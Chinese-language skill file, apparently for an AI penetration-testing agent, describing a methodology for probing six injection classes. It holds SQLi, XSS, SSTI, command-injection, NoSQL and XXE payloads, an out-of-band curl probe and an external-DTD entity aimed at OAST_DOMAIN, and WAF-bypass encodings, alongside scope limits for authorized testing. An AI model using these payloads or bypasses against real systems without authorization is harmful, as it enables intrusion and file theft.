---
name: injection-variation-matrix
description: 按 SQLi/XSS/SSTI/CMDi/NoSQL/XXE 六类构建注入探测与变体矩阵，给出每类首轮载荷、布尔/时间/OAST 盲测通道、编码梯与误报排除口径。需要判断某个参数是否可打，或要向人证明已排除而不是只试过一次时加载。
license: MIT
---

# 注入变体矩阵

一类注入不是一个载荷，是一张矩阵：类目 × 位置 × 通道 × 编码。单点失败只说明该组合失败。

## 适用与前置

| 项 | 要求 |
|---|---|
| 目标类型 | 有可控输入进入解释器的 HTTP 面：query、body、header、cookie、path、上传文件名、XML/JSON 载体 |
| 权限 | 匿名面 + 一个低权限账号；需要对照时用第二身份 |
| 工具 | `curl`、`ffuf`、`sqlmap`（仅作复核）、`interactsh`/带外平台（记 `OAST_DOMAIN`）；XML 类备 `xmlstarlet` 或手写 body |
| 平台工具 | `traffic_search(host=HOST, body_contains=MARK)`、`traffic_get(id)`、`traffic_blob(hash)` 取真实请求响应 |
| 前置结论 | 已有 `entry_points.json`（见 `skills/web-app-assessment/`），没有就先清点入口 |

时间盲测前先测基线抖动：无注入参数连发 5 次取中位数与最大值，抖动超过预期延时的一半就换更长的 `SLEEP`，否则结论不可信。

## 矩阵模型

每次尝试记一行：`{class, entry, position, channel, encoding, payload_ref, http_code, signal}`。判定顺序固定：

1. 通道优先：OAST（最快确认、最少误报）→ 时间 → 布尔 → 回显/报错。
2. 编码后置：先用原样载荷确认通路，被拦再上编码梯，避免把编码失败误读成不存在。
3. 位置扩展：同一载荷至少换到第二个位置（query → body，或 body → header）再决定状态。
4. 交叉复核：`sqlmap -r REQ.txt --batch --level 3 --risk 2` 只用来复核手工结论，不替代首轮判断。

## 六类首轮载荷

SQLi —— 五通道齐全，先布尔后时间：

```text
# 布尔对（差异必须稳定，各发 3 次）
' AND 1=1-- -
' AND 1=2-- -
# 报错 / 联合 / 时间
'
' UNION SELECT NULL,NULL-- -
' AND SLEEP(5)-- -
'; WAITFOR DELAY '00:00:05'-- -
# 库指纹（报错或回显里找）
' AND 1=CAST(@@version AS int)-- -
```

XSS —— 三个 sink 各一次（HTML 体、属性、URL），再看渲染后 DOM：

```html
<script>alert(1)</script>
"><img src=x onerror=alert(1)>
' onmouseover='alert(1)
<a href="javascript:alert(1)">x</a>
<svg/onload=alert(1)>
```

SSTI —— 定界符扫描 + 算术求值 + 错误载荷定引擎：

```text
{{7*7}}        ${7*7}        #{7*7}
<%= 7*7 %>     {7*7}         *{7*7}
@(7*7)
${{<%[%'"}}%\.          # 通用探针，看是否直接报模板错误
{{(1/0).zxy.zxy}}       # 报错回显可定位 Python/Java/Node/PHP/Ruby
```

CMDi —— 分隔符优先，空格被过滤就走变量展开：

```bash
;id
|id
||id
&&id
`id`
$(id)
%0aid
;${IFS}id
```

NoSQL —— 操作符注入要区分「表单语法」与「JSON 语法」：

```text
username[$ne]=toto&password[$ne]=toto
login[$regex]=^adm&pass[$ne]=x
{"username":{"$ne":null},"password":{"$ne":null}}
{"username":{"$gt":""},"password":{"$gt":""}}
{"$where":"sleep(5000)"}
';return true;var x='
```

XXE —— 先回显，再带外；JSON 端点注意 XML 转换：

```xml
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">]><r>&x;</r>
<r xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></r>
<!DOCTYPE r [<!ENTITY % f SYSTEM "http://OAST_DOMAIN/x.dtd">%f;]><r>&send;</r>
```

完整载荷集与来源标注见 `${SKILL_DIR}/references/payload-matrix.md`。

## 盲测通道

| 通道 | 怎么发 | 怎么读 | 陷阱 |
|---|---|---|---|
| 布尔 | 逻辑真/假各 3 次，同 header 同 cookie | 比较状态码、`Content-Length`、关键词、集合大小；差异必须可复现 | 缓存、限流、A/B 分流都会造出假差异，先关缓存再测 |
| 时间 | `SLEEP(5)` / `pg_sleep(5)` / `WAITFOR DELAY` / `sleep(5000)`（NoSQL） | 中位差 ≥ 4s 且对照 < 0.5s 才算 | 服务端超时截断、重试放大、负载抖动；至少 3 次采样 |
| OAST | 载荷内嵌 `OAST_DOMAIN`，等 DNS/HTTP 回连 | 回连时间戳与请求时间对齐，且来源 IP 属目标出口 | 企业 DNS 预取、安全设备主动回连会造假阳性，需比对 UA/路径 |
| 报错 | 触发类型错误或语法错 | 报错文本能定位引擎/库/版本 | 通用 500 页不算证据，要看具体栈或错误码 |

OAST 请求模板：

```bash
curl -sS -o /dev/null -w '%{http_code}\n' \
  "https://TARGET/ENDPOINT?PARAM=%27%3Bcurl%20OAST_DOMAIN%2Fprobe%3B%27"
```

## 编码梯与绕过

同一载荷按顺序升级，每级记 `encoding` 字段，别跳级：

| 级 | 变换 | 适用 |
|---|---|---|
| L0 | 原样 | 基线，必须留档 |
| L1 | URL 单次 → 双次编码 | WAF 只看单次解码 |
| L2 | 大小写混写、关键字拆注释 `/**/`、`UNION/**/SELECT` | 关键字黑名单 |
| L3 | 等价替换：空格→`/**/`、`+`、`%09`、`%0a`、`${IFS}`；`=`→`LIKE`/`IN` | 空格或等号被过滤 |
| L4 | Unicode/全角、超长 UTF-8、overlong 编码 | 规范化不一致 |
| L5 | HPP 与数组化：`PARAM=1&PARAM=PAYLOAD`、`PARAM[]=PAYLOAD`、JSON 重复键 | 取第一个/最后一个不一致 |
| L6 | 分块传输、`Content-Type` 切换、参数挪位置（query→body→header） | 只校验单一位置 |

绕过细节与逐类示例见 `${SKILL_DIR}/references/waf-bypass-and-encoding.md`。任何编码变体都要在**无害探针**（`alert(1)`、`id`、`1=1`）上先验证通路，再换真实载荷。

## 位置矩阵（一次失败 ≠ 不存在）

| 位置 | 例子 | 常被忽略的原因 |
|---|---|---|
| query | `?q=PAYLOAD` | 最常见，WAF 覆盖最好 |
| JSON value | `{"name":"PAYLOAD"}` | 只做 HTML 转义，未做类型校验 |
| JSON key | `{"PAYLOAD":1}` | 批量赋值/原型污染入口 |
| 路径段 | `/files/PAYLOAD/` | 路由框架二次解码 |
| 表单字段 | `filename`、`sort`、`order` | 排序参数常直连 SQL |
| multipart filename | `filename="PAYLOAD.jpg"` | 文件名校验弱于内容校验 |
| Header | `User-Agent`、`X-Forwarded-For`、`Referer` | 进日志/进 SQL/进模板 |
| Cookie | `lang`、`theme`、`tenant` | 被当可信输入 |
| XML 载体 | SOAP、SVG、DOCX | XML 解析器默认开实体 |
| GraphQL | `variables`、`operationName` | 变量绕过标量校验 |

每个类目至少在 3 个位置上试过，`attempts` 才够格写 `ruled-out`。

## 判定与误报

| 现象 | 可能是误报 | 排除方法 |
|---|---|---|
| 页面 500 | 参数类型不匹配、后端偶发 | 同参数发合法值，看是否也 500 |
| 长度变化 | 时间戳、随机 token、A/B 分流 | 同请求连发 3 次取稳定值，去掉动态片段再比 |
| 延时 | GC、限流、慢查询 | 无注入对照同参数采样，抖动超半即弃 |
| 报错含 SQL 关键字 | 应用主动回显的固定文案 | 用无语法错误的近似载荷对比文案 |
| XSS 弹窗 | 只在自己浏览器、DOM 已渲染 | 换第二会话验证存储型；确认执行的是目标源 |
| OAST 回连 | 安全设备预取、搜索引擎爬虫 | 比对回连 UA、路径、时间窗；换独立域名复测 |
| NoSQL 登录成功 | 空口令逻辑、默认账号 | 用错误用户名重复，确认差异来自操作符 |

`proved` 要求：≥2 个通道或 ≥2 个位置给出同向结论，且能重放。只有一个载荷、一次响应 → 记线索。

## 证据与产出

- 落盘 `RESULT_DIR/inj/<class>-<entry>/`：`req.http`、`resp.http`、`payloads.txt`、`diff.txt`、`timing.txt`。
- 平台内绑流量：`traffic_search(host=HOST, body_contains=MARK)` → `traffic_get(id)`；大正文用 `traffic_blob(hash)`。
- 向量表 `vectors.json`：`{class, entry, position, channel, encoding, payload, code, signal, verdict}`，供台账与报告共用。
- 报表交给 `report_finding`：`vulnclass` 用 `sqli`/`xss`/`ssti`/`cmdi`/`nosql`/`xxe`，`evidence` 写复放命令 + 关键输出，`traffic_refs` 带 `baseline` 与 `proof`。
- 结论并入 `coverage.md` 对应 `INJT-*` 行，状态与 `verdict` 一致。

## 边界

只在已登记目标与账号上动作。时间盲注 `SLEEP` ≤5s，单参数采样 ≤10 次；`UNION` 先判列数再取数据，不整表导出；命令注入只跑 `id`/`whoami`/`hostname` 这类只读命令；XXE 只读单文件（`/etc/passwd` 或标记文件），不做实体膨胀（Billion Laughs）；NoSQL/GraphQL 不做全库聚合。发现可写路径即停，先记录再评估。

## 参考

- 类目载荷与来源：`${SKILL_DIR}/references/payload-matrix.md`
- 编码梯与绕过：`${SKILL_DIR}/references/waf-bypass-and-encoding.md`
- 本地知识库：`kb/upstream/patt/SQL Injection/README.md`、`kb/upstream/patt/XSS Injection/`、`kb/upstream/patt/Server Side Template Injection/`、`kb/upstream/patt/Command Injection/`、`kb/upstream/patt/NoSQL Injection/`、`kb/upstream/patt/XXE Injection/`
- 测试项编号：`kb/upstream/wstg/document/11-Injection/`（`04-SQL_Injection.md`、`17-Server-side_Template_Injection.md`、`11-Command_Injection.md`）
